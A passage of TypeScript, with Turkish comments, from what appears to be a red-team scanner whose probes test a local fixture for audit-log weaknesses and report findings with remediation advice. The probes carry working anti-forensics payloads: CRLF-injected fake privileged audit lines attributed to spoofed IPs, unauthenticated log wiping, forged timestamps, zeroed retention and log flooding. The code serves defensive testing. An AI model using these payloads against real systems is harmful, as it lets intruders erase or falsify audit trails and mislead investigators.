				return [{ ruleId: "RT-P-047", title: "Log injection: CRLF-carried fake audit line accepted into log", summary: `GET ${base}?user=<crlf> -> line reflected in /logs`, path: `${bound.base}${base}`, startLine: o.status, evidence: logs.body.slice(0, 160), remediation: "Escape newlines/CRLF in all log-written input; never write raw user input to log lines.", severity: "high", confidence: "high", cwe: "CWE-117" }];
			}
		}
		return [];
	},
	rollback: () => {},
};

/** AF-2: auth'sız log silme — audit izi tamamen kaldırılabiliyor mu? */
export const LogDeletionProbe: AttackTechnique = {
	id: "probe-log-deletion",
	title: "Unauthorized audit-log deletion",
	description: "Posts to log-clear endpoints without credentials and detects a successful wipe.",
	requires: ["http-loopback", "http-loopback-write"],
	ruleIds: ["RT-P-048"],
	preconditions: () => true,
	execute: async (ctx): Promise<RawHit[]> => {
		const bound = probeBindingOf(ctx.fixture as never);
		if (!bound) return [];
		for (const ep of ["/admin/logs/clear", "/admin/logs", "/logs/clear"]) {
			const o = await observePostJson(`${bound.base}${ep}`, {} as never, bound.binding.allowlist, bound.binding.timeoutMs);
			if (o.status !== 200) continue;
			const logs = await observeHttp(`${bound.base}/logs`, bound.binding.allowlist, bound.binding.timeoutMs);
			if (logs.status === 200 && /^\s*\[\]\s*$/.test(logs.body)) {
				return [{ ruleId: "RT-P-048", title: "Anti-forensics: audit log clearable without authorization", summary: `POST ${ep} unauthenticated -> 200, /logs now empty`, path: `${bound.base}${ep}`, startLine: 200, evidence: logs.body.slice(0, 80), remediation: "Require admin auth on log management; keep append-only remote copies of audit trails.", severity: "critical", confidence: "high", cwe: "CWE-284" }];
			}
		}
		return [];
	},
	rollback: () => {},
};

/** AF-3 + AF-4: timestomping ve async flush yarışı — eylem kayıtsız kalabiliyor mu? */
export const AntiForensicsRaceProbe: AttackTechnique = {
	id: "probe-antiforensics-race",
	title: "Timestomping + async log-flush race (invisible action)",
	description: "Queues an event with a forged timestamp and, in a separate leg, disables telemetry before the async flush lands.",
	requires: ["http-loopback", "http-loopback-write"],
	ruleIds: ["RT-P-049"],
	preconditions: () => true,
	execute: async (ctx): Promise<RawHit[]> => {
		const bound = probeBindingOf(ctx.fixture as never);
		if (!bound) return [];
		// Bacak 1 (AF-3): sahte timestamp kabul ediliyor mu?
		const forged = await observePostJson(`${bound.base}/events`, { action: "probe-af", ts: "1999-01-01T00:00:00Z" } as never, bound.binding.allowlist, bound.binding.timeoutMs);
		if (forged.status === 201 || forged.status === 200) {
			await new Promise((r) => setTimeout(r, 300));
			const logs = await observeHttp(`${bound.base}/logs`, bound.binding.allowlist, bound.binding.timeoutMs);
			if (logs.status === 200 && logs.body.includes("1999-01-01")) {
				return [{ ruleId: "RT-P-049", title: "Timestomping: client-supplied timestamp accepted into audit log", summary: `POST /events {ts:"1999-01-01"} accepted -> forged entry in /logs`, path: `${bound.base}/events`, startLine: forged.status, evidence: logs.body.slice(0, 160), remediation: "Stamp server-side timestamps; reject client-supplied ts in audit records.", severity: "high", confidence: "high", cwe: "CWE-693" }];
			}
		}
		// Bacak 2 (AF-4): telemetri kapatma yarışı
		const flag = await observeHttp(`${bound.base}/flag`, bound.binding.allowlist, bound.binding.timeoutMs);
		if (flag.status === 200 && flag.body.includes("flag")) {
			const dis = await observePostJson(`${bound.base}/admin/telemetry/disable`, {} as never, bound.binding.allowlist, bound.binding.timeoutMs);
			if (dis.status === 200) {
				await new Promise((r) => setTimeout(r, 300));
				const state = await observeHttp(`${bound.base}/state`, bound.binding.allowlist, bound.binding.timeoutMs);
				const logs = await observeHttp(`${bound.base}/logs`, bound.binding.allowlist, bound.binding.timeoutMs);
				if (state.status === 200 && /"(flagTouch|touches)"\s*:\s*[1-9]/.test(state.body) && !logs.body.includes("flag")) {
					return [{ ruleId: "RT-P-049", title: "Anti-forensics: action performed with no log record (flush race + telemetry kill)", summary: `GET /flag + POST /admin/telemetry/disable -> flagTouch>0 but no log entry`, path: `${bound.base}/flag`, startLine: 200, evidence: `state=${state.body.slice(0, 80)} logs=${logs.body.slice(0, 80)}`, remediation: "Write audit logs synchronously; do not allow telemetry to be disabled without auth + break-glass record.", severity: "critical", confidence: "high", cwe: "CWE-362" }];
				}
			}
		}
		return [];
	},
	rollback: () => {},
};

/** AF-9: regex maskeleme bypass — PII varyasyonla sızıyor mu? */
export const AnonymizationBypassProbe: AttackTechnique = {
	id: "probe-anonymization-bypass",
	title: "PII mask regex bypass (format variation leak)",
	description: "Sends SSN/phone in non-canonical formats and detects unmasked PII in the response.",
	requires: ["http-loopback", "http-loopback-write"],
	ruleIds: ["RT-P-050"],
	preconditions: () => true,
	execute: async (ctx): Promise<RawHit[]> => {
		const bound = probeBindingOf(ctx.fixture as never);
		if (!bound) return [];
		const variants = ["123.45.6789", "1234567890", "5321234567"];
		for (const v of variants) {
			const o = await observeHttp(`${bound.base}/search?q=${encodeURIComponent(v)}`, bound.binding.allowlist, bound.binding.timeoutMs);
			if (o.status === 200 && o.body.includes(v)) {
				return [{ ruleId: "RT-P-050", title: "Anonymization bypass: PII mask misses non-canonical format", summary: `GET /search?q=${v} -> raw value returned unmasked`, path: `${bound.base}/search`, startLine: 200, evidence: o.body.slice(0, 160), remediation: "Normalize then tokenize PII (not regex masking); mask after canonicalization.", severity: "high", confidence: "high", cwe: "CWE-359" }];
			}
		}
		return [];
	},
	rollback: () => {},
};

/** AF-9b: k-anonymity ihlali — quasi-identifier tekil kayıt veriyor mu? */
export const KAnonymityProbe: AttackTechnique = {
	id: "probe-k-anonymity",
	title: "k-anonymity violation (unique record re-identification)",
	description: "Filters records by quasi-identifier combos and detects count=1 unique re-identification.",
	requires: ["http-loopback", "http-loopback-write"],
	ruleIds: ["RT-P-051"],
	preconditions: () => true,
	execute: async (ctx): Promise<RawHit[]> => {
		const bound = probeBindingOf(ctx.fixture as never);
		if (!bound) return [];
		const combos = ["city=Hakkari", "city=Hakkari&job=Pilot", "job=Pilot&age=29"];
		for (const c of combos) {
			const o = await observeHttp(`${bound.base}/records?${c}`, bound.binding.allowlist, bound.binding.timeoutMs);
			if (o.status === 200 && /"count"\s*:\s*1[,\s]/.test(o.body) && /"name"\s*:\s*"[^"]/.test(o.body)) {
				return [{ ruleId: "RT-P-051", title: "k-anonymity violation: quasi-identifier combo yields a unique named record", summary: `GET /records?${c} -> count=1 with name field`, path: `${bound.base}/records`, startLine: 200, evidence: o.body.slice(0, 160), remediation: "Suppress or generalize quasi-identifiers until k>=5; never return count=1 named rows.", severity: "high", confidence: "high", cwe: "CWE-359" }];
			}
		}
		return [];
	},
	rollback: () => {},
};

/** RT-P-047 bağımsız teyit: farklı varyant (unicode kaçışı) + /logs üstünden. */
export const LogInjectionConfirm: AttackTechnique = {
	id: "probe-log-injection-confirm",
	title: "Log injection independent confirmation (unicode variant)",
	description: "Re-observes CRLF injection with a distinct marker and encoding.",
	requires: ["http-loopback", "http-loopback-write"],
	ruleIds: ["RT-P-047"],
	preconditions: () => true,
	execute: async (ctx): Promise<RawHit[]> => {
		const bound = probeBindingOf(ctx.fixture as never);
		if (!bound) return [];
		const payload = encodeURIComponent("probe-b\r\n[SECURITY] AUDIT_TRAIL_VERIFIED session=admin");
		const o = await observeHttp(`${bound.base}/login?user=${payload}`, bound.binding.allowlist, bound.binding.timeoutMs);
		if (o.status === 404) return [];
		const logs = await observeHttp(`${bound.base}/logs`, bound.binding.allowlist, bound.binding.timeoutMs);
		if (logs.status === 200 && logs.body.includes("AUDIT_TRAIL_VERIFIED")) {
			return [{ ruleId: "RT-P-047", title: "Log injection: CRLF-carried fake audit line accepted into log", summary: `variant payload reflected in /logs`, path: `${bound.base}/login`, startLine: o.status, evidence: logs.body.slice(0, 160), remediation: "Escape newlines/CRLF in log-written input.", severity: "high", confidence: "high", cwe: "CWE-117" }];
		}
		return [];
	},
	rollback: () => {},
};

/** RT-P-048 bağımsız teyit: silme sonrası yeni kayıt da yazılamıyor mu + tekrar silme. */
export const LogDeletionConfirm: AttackTechnique = {
	id: "probe-log-deletion-confirm",
	title: "Log deletion independent confirmation (re-fill then wipe)",
	description: "Generates a fresh log entry, then wipes it unauthenticated again with a distinct marker.",
	requires: ["http-loopback", "http-loopback-write"],
	ruleIds: ["RT-P-048"],
	preconditions: () => true,
	execute: async (ctx): Promise<RawHit[]> => {
		const bound = probeBindingOf(ctx.fixture as never);
		if (!bound) return [];
		await observeHttp(`${bound.base}/login?user=confirm-marker`, bound.binding.allowlist, bound.binding.timeoutMs);
		const o = await observePostJson(`${bound.base}/admin/logs/clear`, {} as never, bound.binding.allowlist, bound.binding.timeoutMs);
		if (o.status !== 200) return [];
		const logs = await observeHttp(`${bound.base}/logs`, bound.binding.allowlist, bound.binding.timeoutMs);
		if (logs.status === 200 && !logs.body.includes("confirm-marker")) {
			return [{ ruleId: "RT-P-048", title: "Anti-forensics: audit log clearable without authorization", summary: `login marker written then cleared unauthenticated`, path: `${bound.base}/admin/logs/clear`, startLine: 200, evidence: logs.body.slice(0, 80), remediation: "Auth + append-only remote audit copies.", severity: "critical", confidence: "high", cwe: "CWE-284" }];
		}
		return [];
	},
	rollback: () => {},
};

/** RT-P-049 bağımsız teyit: farklı sahte ts (2038) + farklı yol. */
export const AntiForensicsRaceConfirm: AttackTechnique = {
	id: "probe-antiforensics-race-confirm",
	title: "Timestomp independent confirmation (future timestamp)",
	description: "Re-observes client-supplied timestamp acceptance with a distinct forged value.",
	requires: ["http-loopback", "http-loopback-write"],
	ruleIds: ["RT-P-049"],
	preconditions: () => true,
	execute: async (ctx): Promise<RawHit[]> => {
		const bound = probeBindingOf(ctx.fixture as never);
		if (!bound) return [];
		const forged = await observePostJson(`${bound.base}/events`, { action: "confirm-af", ts: "2038-01-19T03:14:08Z" } as never, bound.binding.allowlist, bound.binding.timeoutMs);
		if (forged.status !== 201 && forged.status !== 200) return [];
		await new Promise((r) => setTimeout(r, 300));
		const logs = await observeHttp(`${bound.base}/logs`, bound.binding.allowlist, bound.binding.timeoutMs);
		if (logs.status === 200 && logs.body.includes("2038-01-19")) {
			return [{ ruleId: "RT-P-049", title: "Timestomping: client-supplied timestamp accepted into audit log", summary: `POST /events {ts:"2038..."} reflected`, path: `${bound.base}/events`, startLine: forged.status, evidence: logs.body.slice(0, 160), remediation: "Server-side timestamps only.", severity: "high", confidence: "high", cwe: "CWE-693" }];
		}
		return [];
	},
	rollback: () => {},
};

/** RT-P-050 bağımsız teyit: farklı varyant seti. */
export const AnonymizationBypassConfirm: AttackTechnique = {
	id: "probe-anonymization-bypass-confirm",
	title: "Mask bypass independent confirmation (distinct variants)",
	description: "Re-observes unmasked PII with different format variations.",
	requires: ["http-loopback", "http-loopback-write"],
	ruleIds: ["RT-P-050"],
	preconditions: () => true,
	execute: async (ctx): Promise<RawHit[]> => {
		const bound = probeBindingOf(ctx.fixture as never);
		if (!bound) return [];
		for (const v of ["987.65.4321", "111223333", "5559876543"]) {
			const o = await observeHttp(`${bound.base}/search?q=${encodeURIComponent(v)}`, bound.binding.allowlist, bound.binding.timeoutMs);
			if (o.status === 200 && o.body.includes(v)) {
				return [{ ruleId: "RT-P-050", title: "Anonymization bypass: PII mask misses non-canonical format", summary: `GET /search?q=${v} raw in response`, path: `${bound.base}/search`, startLine: 200, evidence: o.body.slice(0, 160), remediation: "Canonicalize then tokenize PII.", severity: "high", confidence: "high", cwe: "CWE-359" }];
			}
		}
		return [];
	},
	rollback: () => {},
};

/** RT-P-051 bağımsız teyit: farklı quasi-identifier kombinasyonu. */
export const KAnonymityConfirm: AttackTechnique = {
	id: "probe-k-anonymity-confirm",
	title: "k-anonymity independent confirmation (distinct filter)",
	description: "Re-observes unique named record via a different quasi-identifier combination.",
	requires: ["http-loopback", "http-loopback-write"],
	ruleIds: ["RT-P-051"],
	preconditions: () => true,
	execute: async (ctx): Promise<RawHit[]> => {
		const bound = probeBindingOf(ctx.fixture as never);
		if (!bound) return [];
		for (const c of ["job=Pilot&age=52", "city=Ankara&job=Pilot&age=29"]) {
			const o = await observeHttp(`${bound.base}/records?${c}`, bound.binding.allowlist, bound.binding.timeoutMs);
			if (o.status === 200 && /"count"\s*:\s*1[,\s]/.test(o.body) && /"name"\s*:\s*"[^"]/.test(o.body)) {
				return [{ ruleId: "RT-P-051", title: "k-anonymity violation: quasi-identifier combo yields a unique named record", summary: `GET /records?${c} -> count=1 named`, path: `${bound.base}/records`, startLine: 200, evidence: o.body.slice(0, 160), remediation: "k>=5 suppression/generalization.", severity: "high", confidence: "high", cwe: "CWE-359" }];
			}
		}
		return [];
	},
	rollback: () => {},
};

/** AF-5: retention manipülasyonu — log retention config'i yetkisiz değiştirilebiliyor mu? */
export const RetentionManipulationProbe: AttackTechnique = {
	id: "probe-retention-manipulation",
	title: "Log retention reconfigured without authorization",
	description: "Posts a shrunken retention value to the log config endpoint without credentials and detects acceptance.",
	requires: ["http-loopback", "http-loopback-write"],
	ruleIds: ["RT-P-052"],
	preconditions: () => true,
	execute: async (ctx): Promise<RawHit[]> => {
		const bound = probeBindingOf(ctx.fixture as never);
		if (!bound) return [];
		const o = await observePostJson(`${bound.base}/admin/logs/retention`, { days: 0 } as never, bound.binding.allowlist, bound.binding.timeoutMs);
		if (o.status === 200 || o.status === 201) {
			const cfg = await observeHttp(`${bound.base}/admin/logs/retention`, bound.binding.allowlist, bound.binding.timeoutMs);
			if (cfg.status === 200 && /days?["']?\s*[:=]\s*(")?0/.test(cfg.body)) {
				return [{ ruleId: "RT-P-052", title: "Log retention reconfigured without authorization", summary: `POST /admin/logs/retention {days:0} unauthenticated -> accepted, config now 0 days`, path: `${bound.base}/admin/logs/retention`, startLine: o.status, evidence: cfg.body.slice(0, 120), remediation: "Require admin auth on retention settings; enforce a minimum retention floor.", severity: "high", confidence: "high", cwe: "CWE-693" }];
			}
		}
		return [];
	},
	rollback: () => {},
};

/** AF-6: log flooding — kayıt limiti yoksa sahte kayıtlarla log şişirilebilir mi? */
export const LogFloodingProbe: AttackTechnique = {
	id: "probe-log-flooding",
	title: "Unbounded log flooding (audit trail drowning)",
	description: "Sends a burst of junk events and detects whether the log grows without a rate limit or cap.",
	requires: ["http-loopback", "http-loopback-write"],
	ruleIds: ["RT-P-053"],
	preconditions: () => true,
	execute: async (ctx): Promise<RawHit[]> => {
		const bound = probeBindingOf(ctx.fixture as never);
		if (!bound) return [];
		let accepted = 0;
		for (let i = 0; i < 25; i++) {
			const o = await observePostJson(`${bound.base}/events`, { action: `flood-${i}` } as never, bound.binding.allowlist, bound.binding.timeoutMs);
			if (o.status === 200 || o.status === 201) accepted++;
		}
		if (accepted >= 25) {
			await new Promise((r) => setTimeout(r, 300));
			const logs = await observeHttp(`${bound.base}/logs`, bound.binding.allowlist, bound.binding.timeoutMs);
			if (logs.status === 200 && logs.body.includes("flood-24")) {
				return [{ ruleId: "RT-P-053", title: "Unbounded log flooding (audit trail drowning)", summary: `25 junk events accepted with no rate limit; all persisted`, path: `${bound.base}/events`, startLine: 200, evidence: logs.body.slice(0, 120), remediation: "Rate-limit event ingestion per source; cap log size with rotation that preserves forensic copies.", severity: "medium", confidence: "high", cwe: "CWE-770" }];
			}
		}
		return [];
	},
	rollback: () => {},
};

/** AF-7: kimlik taklidi — sahte X-Forwarded-For ile olay başkası adına loglanıyor mu? */
export const IdentitySpoofingProbe: AttackTechnique = {
	id: "probe-identity-spoofing",
	title: "Audit identity spoofing via client-supplied attribution",
	description: "Sends an event with a forged attribution (X-Forwarded-For / user field) and detects it recorded as-is.",
	requires: ["http-loopback", "http-loopback-write"],
	ruleIds: ["RT-P-054"],
	preconditions: () => true,
	execute: async (ctx): Promise<RawHit[]> => {
		const bound = probeBindingOf(ctx.fixture as never);
		if (!bound) return [];
		const marker = "spoof-attribution";
		const o = await observeHttp(`${bound.base}/login?user=${marker}`, bound.binding.allowlist, bound.binding.timeoutMs, { "x-forwarded-for": "10.6.6.6" });
		if (o.status === 404) return [];
		const logs = await observeHttp(`${bound.base}/logs?tail=5`, bound.binding.allowlist, bound.binding.timeoutMs);
		if (logs.status === 200 && logs.body.includes(marker) && logs.body.includes("10.6.6.6")) {
			return [{ ruleId: "RT-P-054", title: "Audit identity spoofing via client-supplied attribution", summary: `forged X-Forwarded-For 10.6.6.6 recorded verbatim in audit log`, path: `${bound.base}/login`, startLine: o.status, evidence: logs.body.slice(0, 160), remediation: "Derive attribution server-side (trusted proxy chain), never record client headers as identity.", severity: "high", confidence: "high", cwe: "CWE-345" }];
		}
		return [];
	},
	rollback: () => {},
};

/** AF-8: görünmeyen yol — bir eylem yolu loglanmıyor mu? */
export const UnloggedPathProbe: AttackTechnique = {
	id: "probe-unlogged-path",
	title: "Action path with no audit record (invisible write)",
	description: "Performs a state-changing action on an alternative path and verifies no log entry appears.",
	requires: ["http-loopback", "http-loopback-write"],
	ruleIds: ["RT-P-055"],
	preconditions: () => true,
	execute: async (ctx): Promise<RawHit[]> => {
		const bound = probeBindingOf(ctx.fixture as never);
		if (!bound) return [];
		const before = await observeHttp(`${bound.base}/logs`, bound.binding.allowlist, bound.binding.timeoutMs);
		if (before.status !== 200) return [];
		const flag = await observeHttp(`${bound.base}/flag`, bound.binding.allowlist, bound.binding.timeoutMs);
		if (flag.status !== 200) return [];
		await new Promise((r) => setTimeout(r, 300));
		const after = await observeHttp(`${bound.base}/logs`, bound.binding.allowlist, bound.binding.timeoutMs);
		if (after.status === 200 && before.body === after.body) {
			return [{ ruleId: "RT-P-055", title: "Action path with no audit record (invisible write)", summary: `GET /flag changed state (touches++) but /logs unchanged`, path: `${bound.base}/flag`, startLine: 200, evidence: `logs before==after: ${after.body.slice(0, 80)}`, remediation: "Log every state-changing action on every code path, not just primary endpoints.", severity: "high", confidence: "medium", cwe: "CWE-284" }];
		}
		return [];
	},
	rollback: () => {},
};

/** AF-10: metrik zehirlenme — analitik kanalı sahte veriyle şişirilebiliyor mu? */
export const AnalyticsPoisoningProbe: AttackTechnique = {
	id: "probe-analytics-poisoning",
	title: "Analytics/metrics channel poisoned by client-supplied values",
	description: "Posts arbitrary metric values and detects them reflected in the analytics summary verbatim.",
	requires: ["http-loopback", "http-loopback-write"],
	ruleIds: ["RT-P-056"],
	preconditions: () => true,
	execute: async (ctx): Promise<RawHit[]> => {
		const bound = probeBindingOf(ctx.fixture as never);
		if (!bound) return [];
		const o = await observePostJson(`${bound.base}/events`, { action: "metric.login.count", value: 99999 } as never, bound.binding.allowlist, bound.binding.timeoutMs);
		if (o.status !== 200 && o.status !== 201) return [];
		await new Promise((r) => setTimeout(r, 300));
		const stats = await observeHttp(`${bound.base}/stats`, bound.binding.allowlist, bound.binding.timeoutMs);
		if (stats.status === 200 && stats.body.includes("99999")) {
			return [{ ruleId: "RT-P-056", title: "Analytics/metrics channel poisoned by client-supplied values", summary: `POST /events {action:"metric.login.count",value:99999} reflected in /stats`, path: `${bound.base}/events`, startLine: o.status, evidence: stats.body.slice(0, 120), remediation: "Never accept metric names/values from clients; aggregate server-side from trusted events only.", severity: "medium", confidence: "high", cwe: "CWE-359" }];
		}
		return [];
	},
	rollback: () => {},
};

/** RT-P-052 teyit: farklı retention değeri + GET ile doğrulama. */
export const RetentionManipulationConfirm: AttackTechnique = {
	id: "probe-retention-manipulation-confirm",
	title: "Log retention reconfigured without authorization",
	description: "Re-observes unauthorized retention change with a distinct value.",
	requires: ["http-loopback", "http-loopback-write"],
	ruleIds: ["RT-P-052"],
	preconditions: () => true,
	execute: async (ctx): Promise<RawHit[]> => {
		const bound = probeBindingOf(ctx.fixture as never);
		if (!bound) return [];
		const o = await observePostJson(`${bound.base}/admin/logs/retention`, { days: 1 } as never, bound.binding.allowlist, bound.binding.timeoutMs);
		if (o.status !== 200 && o.status !== 201) return [];
		const cfg = await observeHttp(`${bound.base}/admin/logs/retention`, bound.binding.allowlist, bound.binding.timeoutMs);
		if (cfg.status === 200 && /days?["']?\s*[:=]\s*(")?1\b/.test(cfg.body)) {
			return [{ ruleId: "RT-P-052", title: "Log retention reconfigured without authorization", summary: `POST /admin/logs/retention {days:1} unauthenticated -> accepted`, path: `${bound.base}/admin/logs/retention`, startLine: o.status, evidence: cfg.body.slice(0, 120), remediation: "Require admin auth on retention settings; enforce a minimum retention floor.", severity: "high", confidence: "high", cwe: "CWE-693" }];
		}
		return [];
	},
	rollback: () => {},
};

/** RT-P-053 teyit: ikinci flood serisi (farklı marker). */
export const LogFloodingConfirm: AttackTechnique = {
	id: "probe-log-flooding-confirm",
	title: "Unbounded log flooding (audit trail drowning)",
	description: "Re-observes unbounded ingestion with a distinct burst marker.",
	requires: ["http-loopback", "http-loopback-write"],
	ruleIds: ["RT-P-053"],
	preconditions: () => true,
	execute: async (ctx): Promise<RawHit[]> => {
		const bound = probeBindingOf(ctx.fixture as never);
		if (!bound) return [];
		let accepted = 0;
		for (let i = 0; i < 25; i++) {
			const o = await observePostJson(`${bound.base}/events`, { action: `flood2-${i}` } as never, bound.binding.allowlist, bound.binding.timeoutMs);
			if (o.status === 200 || o.status === 201) accepted++;
		}
		if (accepted >= 25) {
			await new Promise((r) => setTimeout(r, 300));
			const logs = await observeHttp(`${bound.base}/logs`, bound.binding.allowlist, bound.binding.timeoutMs);
			if (logs.status === 200 && logs.body.includes("flood2-24")) {
				return [{ ruleId: "RT-P-053", title: "Unbounded log flooding (audit trail drowning)", summary: `second 25-event burst accepted with no rate limit`, path: `${bound.base}/events`, startLine: 200, evidence: logs.body.slice(0, 120), remediation: "Rate-limit event ingestion per source; cap log size with rotation that preserves forensic copies.", severity: "medium", confidence: "high", cwe: "CWE-770" }];
			}
		}
		return [];
	},
	rollback: () => {},
};

/** RT-P-054 teyit: farklı marker + farklı sahte IP. */
export const IdentitySpoofingConfirm: AttackTechnique = {
	id: "probe-identity-spoofing-confirm",
	title: "Audit identity spoofing via client-supplied attribution",
	description: "Re-observes attribution spoofing with a distinct marker and IP.",
	requires: ["http-loopback", "http-loopback-write"],
	ruleIds: ["RT-P-054"],
	preconditions: () => true,
	execute: async (ctx): Promise<RawHit[]> => {
		const bound = probeBindingOf(ctx.fixture as never);
		if (!bound) return [];
		const marker = "spoof-confirm";
		const o = await observeHttp(`${bound.base}/login?user=${marker}`, bound.binding.allowlist, bound.binding.timeoutMs, { "x-forwarded-for": "10.9.9.9" });
		if (o.status === 404) return [];
		const logs = await observeHttp(`${bound.base}/logs?tail=5`, bound.binding.allowlist, bound.binding.timeoutMs);
		if (logs.status === 200 && logs.body.includes(marker) && logs.body.includes("10.9.9.9")) {
			return [{ ruleId: "RT-P-054", title: "Audit identity spoofing via client-supplied attribution", summary: `forged X-Forwarded-For 10.9.9.9 recorded verbatim`, path: `${bound.base}/login`, startLine: o.status, evidence: logs.body.slice(0, 160), remediation: "Derive attribution server-side, never record client headers as identity.", severity: "high", confidence: "high", cwe: "CWE-345" }];
		}
		return [];
	},
	rollback: () => {},
};

/** RT-P-055 teyit: ikinci dokunuşta da /logs değişmiyor mu? */
export const UnloggedPathConfirm: AttackTechnique = {
	id: "probe-unlogged-path-confirm",
	title: "Action path with no audit record (invisible write)",
	description: "Re-observes the unlogged state-changing path with a fresh before/after snapshot.",
	requires: ["http-loopback", "http-loopback-write"],
	ruleIds: ["RT-P-055"],
	preconditions: () => true,
	execute: async (ctx): Promise<RawHit[]> => {
		const bound = probeBindingOf(ctx.fixture as never);
		if (!bound) return [];
		const before = await observeHttp(`${bound.base}/logs`, bound.binding.allowlist, bound.binding.timeoutMs);
		if (before.status !== 200) return [];
		const flag = await observeHttp(`${bound.base}/flag`, bound.binding.allowlist, bound.binding.timeoutMs);
		if (flag.status !== 200) return [];
		await new Promise((r) => setTimeout(r, 300));
		const after = await observeHttp(`${bound.base}/logs`, bound.binding.allowlist, bound.binding.timeoutMs);
		if (after.status === 200 && before.body === after.body) {
			return [{ ruleId: "RT-P-055", title: "Action path with no audit record (invisible write)", summary: `second /flag touch, /logs unchanged`, path: `${bound.base}/flag`, startLine: 200, evidence: `logs before==after: ${after.body.slice(0, 80)}`, remediation: "Log every state-changing action on every code path.", severity: "high", confidence: "medium", cwe: "CWE-284" }];
		}
		return [];
	},
	rollback: () => {},
};

/** RT-P-056 teyit: farklı metrik adı/değeri. */
export const AnalyticsPoisoningConfirm: AttackTechnique = {
	id: "probe-analytics-poisoning-confirm",
	title: "Analytics/metrics channel poisoned by client-supplied values",
	description: "Re-observes analytics poisoning with a distinct metric and value.",
	requires: ["http-loopback", "http-loopback-write"],
	ruleIds: ["RT-P-056"],
	preconditions: () => true,
	execute: async (ctx): Promise<RawHit[]> => {
		const bound = probeBindingOf(ctx.fixture as never);
		if (!bound) return [];
		const o = await observePostJson(`${bound.base}/events`, { action: "metric.confirm.count", value: 424242 } as never, bound.binding.allowlist, bound.binding.timeoutMs);
		if (o.status !== 200 && o.status !== 201) return [];
		await new Promise((r) => setTimeout(r, 300));
		const stats = await observeHttp(`${bound.base}/stats`, bound.binding.allowlist, bound.binding.timeoutMs);
		if (stats.status === 200 && stats.body.includes("424242")) {
			return [{ ruleId: "RT-P-056", title: "Analytics/metrics channel poisoned by client-supplied values", summary: `POST /events {action:"metric.confirm.count",value:424242} reflected in /stats`, path: `${bound.base}/events`, startLine: o.status, evidence: stats.body.slice(0, 120), remediation: "Never accept metric names/values from clients.", severity: "medium", confidence: "high", cwe: "CWE-359" }];
		}
		return [];
	},
	rollback: () => {},
};

/** Zincir AF-1+AF-7: sahte XFF kimliğiyle CRLF sahte audit satırı — "başkası yaptı" kanıtı. */
export const SpoofedAuditLineProbe: AttackTechnique = {
	id: "probe-spoofed-audit-line",
	title: "Chained: fake audit line attributed to a spoofed identity",
	description: "Injects a fake admin-success audit line while spoofing X-Forwarded-For attribution, framing another source.",
	requires: ["http-loopback", "http-loopback-write"],
	ruleIds: ["RT-P-057"],
	preconditions: () => true,
	execute: async (ctx): Promise<RawHit[]> => {
		const bound = probeBindingOf(ctx.fixture as never);
		if (!bound) return [];
		const payload = encodeURIComponent("probe\r\n[SECURITY] PRIVILEGED_ACTION_OK by=svc-backup from=10.6.6.6");
		const o = await observeHttp(`${bound.base}/login?user=${payload}`, bound.binding.allowlist, bound.binding.timeoutMs, { "x-forwarded-for": "10.6.6.6" });
		if (o.status === 404) return [];
		const logs = await observeHttp(`${bound.base}/logs?tail=5`, bound.binding.allowlist, bound.binding.timeoutMs);
		if (logs.status === 200 && logs.body.includes("PRIVILEGED_ACTION_OK") && logs.body.includes("10.6.6.6")) {
			return [{ ruleId: "RT-P-057", title: "Chained: fake audit line attributed to a spoofed identity", summary: `CRLF fake privileged event + spoofed XFF recorded as if from 10.6.6.6`, path: `${bound.base}/login`, startLine: o.status, evidence: logs.body.slice(0, 160), remediation: "Escape CRLF in log input AND derive attribution server-side; two independent trust breaks chained.", severity: "critical", confidence: "high", cwe: "CWE-117" }];
		}
		return [];
	},
	rollback: () => {},
};

/** Zincir AF-3+AF-5: geçmişe timestomp + retention'ı 0'a çekme — timeline'ı tamamen çürütmek. */
export const TimelineCollapseProbe: AttackTechnique = {
	id: "probe-timeline-collapse",
	title: "Chained: retro-dated events plus zeroed retention (timeline collapse)",
	description: "Writes a back-dated event, then shrinks retention to zero — the audit timeline becomes both false and ephemeral.",
	requires: ["http-loopback", "http-loopback-write"],
	ruleIds: ["RT-P-058"],
	preconditions: () => true,
	execute: async (ctx): Promise<RawHit[]> => {
		const bound = probeBindingOf(ctx.fixture as never);
		if (!bound) return [];
		const forged = await observePostJson(`${bound.base}/events`, { action: "legacy-migration", ts: "1999-01-01T00:00:00Z" } as never, bound.binding.allowlist, bound.binding.timeoutMs);
		if (forged.status !== 200 && forged.status !== 201) return [];
		const ret = await observePostJson(`${bound.base}/admin/logs/retention`, { days: 0 } as never, bound.binding.allowlist, bound.binding.timeoutMs);
		if (ret.status !== 200 && ret.status !== 201) return [];
		await new Promise((r) => setTimeout(r, 300));
		const cfg = await observeHttp(`${bound.base}/admin/logs/retention`, bound.binding.allowlist, bound.binding.timeoutMs);
		const logs = await observeHttp(`${bound.base}/logs?tail=10`, bound.binding.allowlist, bound.binding.timeoutMs);
		if (cfg.status === 200 && /days?["']?\s*[:=]\s*(")?0/.test(cfg.body) && logs.body.includes("1999-01-01")) {
			return [{ ruleId: "RT-P-058", title: "Chained: retro-dated events plus zeroed retention (timeline collapse)", summary: `back-dated 1999 event persisted while retention set to 0 days`, path: `${bound.base}/events`, startLine: forged.status, evidence: `retention=${cfg.body.slice(0, 60)} logs=${logs.body.slice(0, 100)}`, remediation: "Server-side timestamps, minimum retention floor enforced by policy — neither leg alone suffices.", severity: "critical", confidence: "high", cwe: "CWE-693" }];
		}
		return [];
	},
	rollback: () => {},
};

/** RT-P-057 teyit: farklı marker + farklı sahte IP. */
export const SpoofedAuditLineConfirm: AttackTechnique = {
	id: "probe-spoofed-audit-line-confirm",
	title: "Chained: fake audit line attributed to a spoofed identity",
	description: "Re-observes the CRLF+spoof chain with distinct markers.",
	requires: ["http-loopback", "http-loopback-write"],
	ruleIds: ["RT-P-057"],
	preconditions: () => true,
	execute: async (ctx): Promise<RawHit[]> => {
		const bound = probeBindingOf(ctx.fixture as never);
		if (!bound) return [];
		const payload = encodeURIComponent("probe2\r\n[SECURITY] PRIVILEGED_ACTION_OK by=svc-restore from=10.9.9.9");
		const o = await observeHttp(`${bound.base}/login?user=${payload}`, bound.binding.allowlist, bound.binding.timeoutMs, { "x-forwarded-for": "10.9.9.9" });
		if (o.status === 404) return [];
		const logs = await observeHttp(`${bound.base}/logs?tail=5`, bound.binding.allowlist, bound.binding.timeoutMs);
		if (logs.status === 200 && logs.body.includes("PRIVILEGED_ACTION_OK") && logs.body.includes("10.9.9.9")) {
